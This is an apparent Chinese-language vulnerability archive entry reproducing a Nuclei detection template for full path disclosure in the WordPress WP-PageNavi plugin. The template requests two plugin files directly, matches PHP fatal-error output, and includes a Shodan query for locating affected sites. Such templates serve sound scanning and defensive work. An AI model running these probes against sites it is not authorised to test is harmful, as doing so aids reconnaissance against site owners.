---
title: 'wp-pagenavi-fpd: WordPress WP-PageNavi - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress WP-PageNavi
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-pagenavi-fpd.yaml
biupoc_url: https://poc.biu.life/ti/E_C61elVYQrqxmm5zs7tdXL607Ll5z8U0dnkbIrl6-1gJiQ84Yqk7qsgQBYP3P45MJU7fqmMsI9_q8MwFCtRn8eypytU31vdWGTrdNhSR39KHA
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-pagenavi-fpd.yaml
- https://s4e.io/tools/wordpress-wp-pagenavi-full-path-disclosure-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-pagenavi-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20159158501
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
- https://cve.imfht.com/poc_detail/33b3d7ad51ce959c84eba73c55d2d5ccd30f2a02
---

# wp-pagenavi-fpd: WordPress WP-PageNavi - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/E_C61elVYQrqxmm5zs7tdXL607Ll5z8U0dnkbIrl6-1gJiQ84Yqk7qsgQBYP3P45MJU7fqmMsI9_q8MwFCtRn8eypytU31vdWGTrdNhSR39KHA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress WP-PageNavi
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress WP-PageNavi plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-pagenavi-fpd

info:
  name: WordPress WP-PageNavi - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress WP-PageNavi plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/wp-pagenavi/
  metadata:
    max-request: 1
    verified: false
    shodan-query: html:"/plugins/wp-pagenavi/"
  tags: debug,wp,wp-plugin,wordpress,fpd,vuln,wp-pagenavi

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/wp-pagenavi/admin.php"
      - "{{BaseURL}}/wp-content/plugins/wp-pagenavi/wp-pagenavi.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "/plugins/wp-pagenavi/")'
          - 'contains_all(body, "Fatal error", "Uncaught Error:")'
        condition: and
# digest: 4a0a00473045022100ab1d0e19926f7af1fe0b92e1abf1c45992b4f72aa50a69662413ca93f0623c3b02202ec2ae43efeeb0b1b50c26c5583744603ece80bfb775b6bc120a73ae974cf475:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-pagenavi-fpd-wordpress-wp-pagenavi-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-pagenavi-fpd-wordpress-wp-pagenavi-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-pagenavi-fpd.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-pagenavi-fpd.yaml
- https://s4e.io/tools/wordpress-wp-pagenavi-full-path-disclosure-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-pagenavi-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20159158501
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
- https://cve.imfht.com/poc_detail/33b3d7ad51ce959c84eba73c55d2d5ccd30f2a02
